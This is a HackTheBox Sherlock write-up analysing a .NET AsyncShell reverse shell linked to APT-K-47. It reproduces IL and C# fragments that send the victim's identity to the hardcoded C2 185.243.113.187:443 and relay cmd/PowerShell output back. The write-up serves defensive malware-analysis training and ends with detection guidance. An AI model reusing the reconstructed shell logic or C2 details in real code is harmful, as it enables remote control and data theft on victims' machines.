---
title: "HackTheBox — FortySeven-2 (Sherlock)"
machine: "FortySeven-2"
image: /machines/fortyseven-2.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Easy"
os: "Windows"
date: "2026-12-21"
tags: ["sherlock", "dfir", "malware-analysis", "dotnet", "csharp", "reverse-shell", "asyncshell", "apt-k-47", "mysterious-elephant", "knownsec-404"]
summary: "A Very Easy .NET malware analysis Sherlock: a 12.8 KB C# reverse shell linked to APT-K-47/Mysterious Elephant and Knownsec 404's AsyncShell, hardcoded to 185.243.113.187:443 with cmd/PowerShell execution and an exit stdin handshake."
---

## Overview

**FortySeven-2** is the malware-analysis follow-up to **FortySeven-1** (APT-K-47 / Mysterious Elephant threat-intelligence profiling). The artifact is a tiny managed PE: a 12.8 KB C#/.NET command-and-control client that opens a raw TCP connection to a hardcoded IP, identifies the victim with `username hostname`, receives commands, executes them through `cmd.exe` (or `powershell` for commands beginning with that keyword), and writes the output back to the socket.

The sample hash is one of the known **Knownsec 404 Advanced Threat Intelligence Team** IOCs for **AsyncShell**. The group's public write-up calls the async shell family `AsyncShell`; this build is the earlier cmd/PowerShell-capable generation rather than the TLS-wrapped AsyncShell-v2 or later variants.

> **Safety:** this is live malware. Do **not** execute it. Everything below is static analysis from a disposable directory.

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | Original file name of the executable | `04122023.exe` |
| 2 | Listed creation time of the executable | `2084-05-12 10:09:17` |
| 3 | What Knownsec 404 called the executable | `AsyncShell` |
| 4 | Framework used to build the executable | `.NET` |
| 5 | Longer of the two suspicious process-execution imports flagged by PE Studio | `UseShellExecute` |
| 6 | Hardcoded C2 IP address | `185.243.113.187` |
| 7 | C2 port | `443` |
| 8 | Keyword that cleanly terminates the session | `exit` |
| 9 | Prefix that selects a different interpreter | `powershell` |

## Artifact and safe extraction

`FortySeven-2.zip` is password-protected with the Sherlock archive password `hacktheblue`. It contains a warning text file and a second, password-protected ZIP:

```bash
mkdir fortyseven2 && cd fortyseven2
7z x -p'hacktheblue' ~/Downloads/FortySeven-2.zip
# DANGER.txt reveals the nested archive password
cat DANGER.txt

mkdir sample
7z x -p'dYzFM3K0tyg&' -osample DANGER.zip
find sample -type f -maxdepth 1 -print
```

The nested ZIP extracts one extensionless file whose name is its SHA-256:

```text
sample/5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4
```

Hashes and sizes from the live artifact:

```text
7e6a28b27b6e15c87eaa8953f06956067b658debce9d63c9352e6b9031d07322  FortySeven-2.zip                    (outer archive)
d747ee95d5b605998137ddb67976007578e1380f6838171ce3c03ddb18c1b28a  DANGER.zip                          (nested archive)
a53920ac9ef21f87ad6564598887316bf0c3acdd91ce3baa37fb53892382a332  DANGER.txt
5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4  5488dbae…bea3c4                    (12800 bytes)
```

The sample's own filename is its SHA-256, and the same hash appears in the Knownsec 404 AsyncShell IOC list. Remember the `&` is part of the nested password and must be quoted in the shell.

## 1. File identity, compiler stamp, and framework (Tasks 1, 2, 4)

`file` identifies a managed Windows GUI executable:

```bash
file sample/5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4
# PE32 executable (GUI) Intel 80386 Mono/.Net assembly, for MS Windows

exiftool sample/5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4
```

Relevant metadata:

```text
File Type                 : Win32 EXE
MIME Type                 : application/octet-stream
Machine Type              : Intel 386 or later, and compatibles
Time Stamp                : 2084:05:12 07:09:17-03:00
File Version Number       : 1.0.0.0
Product Version Number    : 1.0.0.0
File Description          : 04122023
Internal Name             : 04122023.exe
Original File Name        : 04122023.exe
Product Name              : 04122023
Assembly Version          : 1.0.0.0
```

The version resource and managed assembly both carry the original name **`04122023.exe`**.

The PE `IMAGE_FILE_HEADER.TimeDateStamp` is `0xD71C6DCD` (`3608964557`), which decodes to **`2084-05-12 10:09:17` UTC**. PE Studio displays the same field as `compiler > stamp: Fri May 12 10:09:17 2084`; `exiftool` renders it in the machine's local BRT offset as `2084:05:12 07:09:17-03:00`. The future date is simply the value listed in the header (and on VirusTotal/PE Studio's details), not the ZIP's 2026 file timestamp.

For the framework:

```text
#Strings / #US metadata:
.NETFramework,Version=v4.7.2
FrameworkDisplayName
.NET Framework 4.7.2

PE import table:
mscoree.dll  _CorExeMain

CLR header:
MetaDataRva 0x2DE4  MetaDataSize 0x1924  Flags 0x20003  EntryPointToken 0x06000009
```

PE Studio's `file > signature > tooling` line reports `Microsoft Visual C# / Basic .NET | Microsoft.NET`. This is a managed **`.NET`** assembly (the exact challenge answer is the four-character `.NET`; the metadata specifically targets .NET Framework 4.7.2 and references `mscorlib` and `System` 4.0.0.0).

- **Task 1 — original file name:** `04122023.exe`
- **Task 2 — listed creation time:** `2084-05-12 10:09:17`
- **Task 4 — framework:** `.NET`

## 2. Knownsec 404 naming and family attribution (Task 3)

The first challenge's readings were:

- Kaspersky GReAT, *Mysterious Elephant: a growing threat*: <https://securelist.com/mysterious-elephant-apt-ttps-and-tools/117596/>
- Knownsec 404, *APT-K-47 (Mysterious Elephant): A New APT Organization in South Asia*: <https://medium.com/@knownsec404team/apt-k-47-mysterious-elephant-a-new-apt-organization-in-south-asia-5c66f954477>
- Knownsec 404, *Unveiling the Past and Present of APT-K-47 Weapon: Asyncshell*: <https://medium.com/@knownsec404team/unveiling-the-past-and-present-of-apt-k-47-weapon-asyncshell-5a98f75c2d68>

The Asyncshell article states that the payload "uses Async programming to implement shell functionality, so it is named **AsyncShell**, and for the convenience of subsequent version descriptions, it is noted as AsyncShell-v1". Its IOC section lists the exact sample hash `5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4`.

The article describes AsyncShell-v1 as supporting **cmd commands and powershell commands**. That matches the static code here: it defaults to `cmd /c`, switches to `powershell` for commands starting with that word, and uses plain `TcpClient.GetStream()` rather than an `SslStream`. Later versions (v2 onward) changed transport/obfuscation/attack chain. The version family is therefore Knownsec's **AsyncShell**.

- **Task 3 — Knownsec 404 name:** `AsyncShell`

## 3. PE Studio imports and `ProcessStartInfo` (Task 5)

PE Studio parses the managed method references as imports. Its indicator table highlights the process-execution path, including `imports > flag` → `set_UseShellExecute` (`ProcessStartInfo.UseShellExecute`). Alongside `Process.Start`, these are the two process-launch APIs that stand out in this tiny binary.

The relevant metadata references are:

```text
ProcessStartInfo::.ctor
ProcessStartInfo::set_FileName
ProcessStartInfo::set_Arguments
ProcessStartInfo::set_RedirectStandardInput
ProcessStartInfo::set_RedirectStandardOutput
ProcessStartInfo::set_RedirectStandardError
ProcessStartInfo::set_UseShellExecute
ProcessStartInfo::set_CreateNoWindow
Process::.ctor
Process::set_StartInfo
Process::Start
Process::get_StandardInput
Process::get_StandardOutput
Process::get_StandardError
```

The PE Studio setter name is `set_UseShellExecute` (19 characters including `set_`). The challenge asks for the longer property/import name itself; without the setter prefix, **`UseShellExecute`** is 15 characters and is longer than `Process.Start`'s property name `Start` / `Process.Start`.

- **Task 5 — longer flagged import name:** `UseShellExecute`

## 4. Decompiling the C# state machines

The executable has no native payload to speak of: it imports only `_CorExeMain`, and its logic lives in managed IL. `dnfile` parses the CLR metadata and `dncil` disassembles each `MethodDef` body. The reproducible static-analysis setup is:

```bash
python3 -m venv venv
./venv/bin/pip install dnfile dncil pefile beautifulsoup4
```

A minimal reader is enough to turn each `MethodDef.Rva` into IL:

```python
from dncil.cil.body import CilMethodBody
from dncil.cil.body.reader import CilMethodBodyReaderBase
import dnfile

pe = dnfile.dnPE("sample/5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4")

class Reader(CilMethodBodyReaderBase):
    def __init__(self, pe): self.pe, self.pos = pe, 0
    def read(self, n):
        data = self.pe.get_data(self.pos, n)
        self.pos += len(data)
        return data
    def tell(self): return self.pos
    def seek(self, rva): self.pos = rva; return self.pos

for index, method in enumerate(pe.net.mdtables.MethodDef, 1):
    if not method.Rva: continue
    reader = Reader(pe); reader.seek(method.Rva)
    body = CilMethodBody(reader)
    print(index, method.Name, hex(method.Rva))
    for insn in body.instructions:
        print(f"{insn.offset:04X}: {insn.opcode.name:15} {insn.operand}")
```

The useful managed classes and async state machines are:

```text
Client
  Main()                         -> Main>d__5::MoveNext
  ConnectAndExecuteAsync()       -> <ConnectAndExecuteAsync>d__6::MoveNext
  ProcessCommandsAsync()         -> <ProcessCommandsAsync>d__7::MoveNext
  SendIdentificationDataAsync()  -> <SendIdentificationDataAsync>d__8::MoveNext
  ReceiveCommandAsync()          -> <ReceiveCommandAsync>d__9::MoveNext
  ExecuteCommandAsync()          -> <ExecuteCommandAsync>d__10::MoveNext
                                    and <<ExecuteCommandAsync>b__0>d::MoveNext
```

`#Strings` exposes the expected names (`Client`, `ServerIP`, `MaxReconnectionAttempts`, `ConnectAndExecuteAsync`, `SendIdentificationDataAsync`, `ProcessCommandsAsync`, `ReceiveCommandAsync`, `ExecuteCommandAsync`, `ExecuteCommandAsync>b__0`). Decoding the UTF-16 `#US` user-string heap gives the runtime constants:

```text
185.243.113.187
Connected to server.
Error connecting to the server: 
Connection lost. Reconnecting...
Error executing command: 
Error occurred: 
Attempting to reconnect in {0} seconds...
Exiting the application.
Max reconnection attempts reached. Exiting the application.
exit
Server disconnected.
cmd
/c 
powershell
Command: 
\nOutput:\n
```

## 5. Hardcoded C2 and port (Tasks 6–7)

`<ConnectAndExecuteAsync>d__6::MoveNext` begins by constructing a `TcpClient` and connecting with a literal `ldstr` IP and `ldc.i4` port. The relevant IL is:

```text
229C: ldarg.0
229D: ldfld           <clientSocket>5__2
22A2: ldstr           string token(0x70000001) ; "185.243.113.187"
22A7: ldc.i4          443
22AC: callvirt        TcpClient::ConnectAsync
...
2306: ldstr           "Connected to server."
230B: call            Console::WriteLine
2310: ldarg.0
2317: callvirt        TcpClient::GetStream
231C: stfld           <stream>5__3
2333: call            SendIdentificationDataAsync
238D: call            ProcessCommandsAsync
```

The raw bytes at RVA `0x22A7` are `20 BB 01 00 00`: opcode `ldc.i4` followed by little-endian `0x000001BB` = **443**. The class opens a plain `NetworkStream` via `GetStream()`; despite the port number, there is no TLS/SSL stream in this build.

After the connection, `SendIdentificationDataAsync` sends:

```csharp
string id = Environment.UserName + " " + Environment.MachineName;
byte[] bytes = Encoding.ASCII.GetBytes(id);
await stream.WriteAsync(bytes, 0, bytes.Length);
```

`Main` keeps `isRunning = true`, allows up to `50` reconnection attempts, and waits a random `2000`–`8000` ms between retries. The failure messages match the decoded `#US` strings.

- **Task 6 — C2 IP:** `185.243.113.187`
- **Task 7 — C2 port:** `443`

## 6. Command loop, `exit`, and the PowerShell branch (Tasks 8–9)

The inner command worker is the `<<ExecuteCommandAsync>b__0>d::MoveNext` state machine. Its setup constructs a `ProcessStartInfo` with:

```text
2AFE: newobj          ProcessStartInfo::.ctor
2B04: ldstr           "cmd"
2B09: callvirt        ProcessStartInfo::set_FileName
2B0F: ldstr           "/c "
2B14: ldloc.1         ; command
2B1A: call            String::Concat
2B1F: callvirt        ProcessStartInfo::set_Arguments
2B25: ldc.i4.1        set_RedirectStandardInput
2B2C: ldc.i4.1        set_RedirectStandardOutput
2B33: ldc.i4.1        set_RedirectStandardError
2B3A: ldc.i4.0        set_UseShellExecute
2B41: ldc.i4.1        set_CreateNoWindow
2B47: stloc.2         ; psi
```

It then checks the command prefix case-insensitively:

```text
2B48: ldloc.1
2B4E: callvirt        String::ToLower
2B53: ldstr           "powershell"
2B58: callvirt        String::StartsWith
2B5D: brfalse.s       ... ; leave FileName = "cmd"
2B5F: ldloc.2
2B60: ldstr           "powershell"
2B65: callvirt        ProcessStartInfo::set_FileName
```

Thus the default interpreter is `cmd.exe` with `/c <command>`, while a command whose lower-cased form **starts with `powershell`** swaps the executable's `FileName` to `powershell`. In other words, the command must begin with **`powershell`** to select a different interpreter.

After starting the process, the worker immediately terminates the child interpreter's input loop:

```text
2B95: callvirt        Process::Start
2BA1: callvirt        Process::get_StandardInput
2BA6: ldstr           "exit"
2BAB: callvirt        TextWriter::WriteLine
2BB1: callvirt        Process::get_StandardInput
2BBB: callvirt        TextWriter::Close
2BC1: callvirt        Process::get_StandardOutput
2BCB: callvirt        TextReader::ReadToEndAsync
```

So the literal keyword written to stdin to cleanly end the spawned shell is **`exit`**. The worker then reads stdout and stderr to EOF and formats the reply for the C2:

```csharp
string response = "Command: " + command + "\nOutput:\n" + output
                + Environment.NewLine + stderr;
byte[] reply = Encoding.ASCII.GetBytes(response);
await stream.WriteAsync(reply, 0, reply.Length);
```

The receive loop (`ReceiveCommandAsync`) reads until newline/EOF, and `ProcessCommandsAsync` dispatches `ExecuteCommandAsync`; `"exit"` is also the control string that ends the child process. The outer `Main` loop uses the reconnection messages when the socket drops.

- **Task 8 — clean-termination keyword:** `exit`
- **Task 9 — different-interpreter prefix:** `powershell`

## Defensive takeaways

- **Detect .NET assemblies importing `ProcessStartInfo`/`Process.Start` plus socket APIs.** This sample combines `TcpClient`, `ConnectAsync`, `NetworkStream`, `ProcessStartInfo`, `RedirectStandardInput`, `UseShellExecute=false`, and `CreateNoWindow=true` in one small managed executable — a high-signal reverse-shell cluster.
- **Treat `185.243.113.187:443` as malicious C2 infrastructure.** The raw TCP stream to port 443 is not HTTPS; TLS inspection assumptions will miss it, while egress filtering and flow telemetry on destination IP/port still apply.
- **Monitor process ancestry and command lines.** A long-lived process spawning `cmd.exe /c` or `powershell` and immediately writing `exit` to the child's stdin is abnormal for interactive administration. Alert on `ProcessStartInfo.UseShellExecute=false` combined with redirected stdio, hidden windows, and network connections from the same process.
- **Hunt for the hash and related AsyncShell/APT-K-47 IOCs.** Search endpoint telemetry for `5488dbae6130ffd0a0840a1cce2b5add22967697c23c924150966eaecebea3c4`, `04122023.exe`, unsigned managed binaries with assembly name `04122023`, and connections to `185.243.113.187`.
- **Do not execute the sample outside an isolated analysis VM.** The outer archive's warning is genuine; static disassembly with `dnfile`/`dncil` or a decompiler is sufficient to recover every C2 constant and command path.

## References

- HackTheBox Sherlock — FortySeven-2: <https://app.hackthebox.com/sherlocks/FortySeven-2>
- HackTheBox Sherlock — FortySeven-1: <https://app.hackthebox.com/sherlocks/FortySeven-1>
- Knownsec 404 Advanced Threat Intelligence Team, *Unveiling the Past and Present of APT-K-47 Weapon: Asyncshell* (Nov. 22, 2024): <https://medium.com/@knownsec404team/unveiling-the-past-and-present-of-apt-k-47-weapon-asyncshell-5a98f75c2d68>
- Kaspersky GReAT, *Mysterious Elephant: a growing threat*: <https://securelist.com/mysterious-elephant-apt-ttps-and-tools/117596/>
- Knownsec 404, *APT-K-47 (Mysterious Elephant): A New APT Organization in South Asia*: <https://medium.com/@knownsec404team/apt-k-47-mysterious-elephant-a-new-apt-organization-in-south-asia-5c66f954477>
- MITRE ATT&CK — T1059 Command and Scripting Interpreter; T1071 Application Layer Protocol; T1041 Exfiltration Over C2 Channel
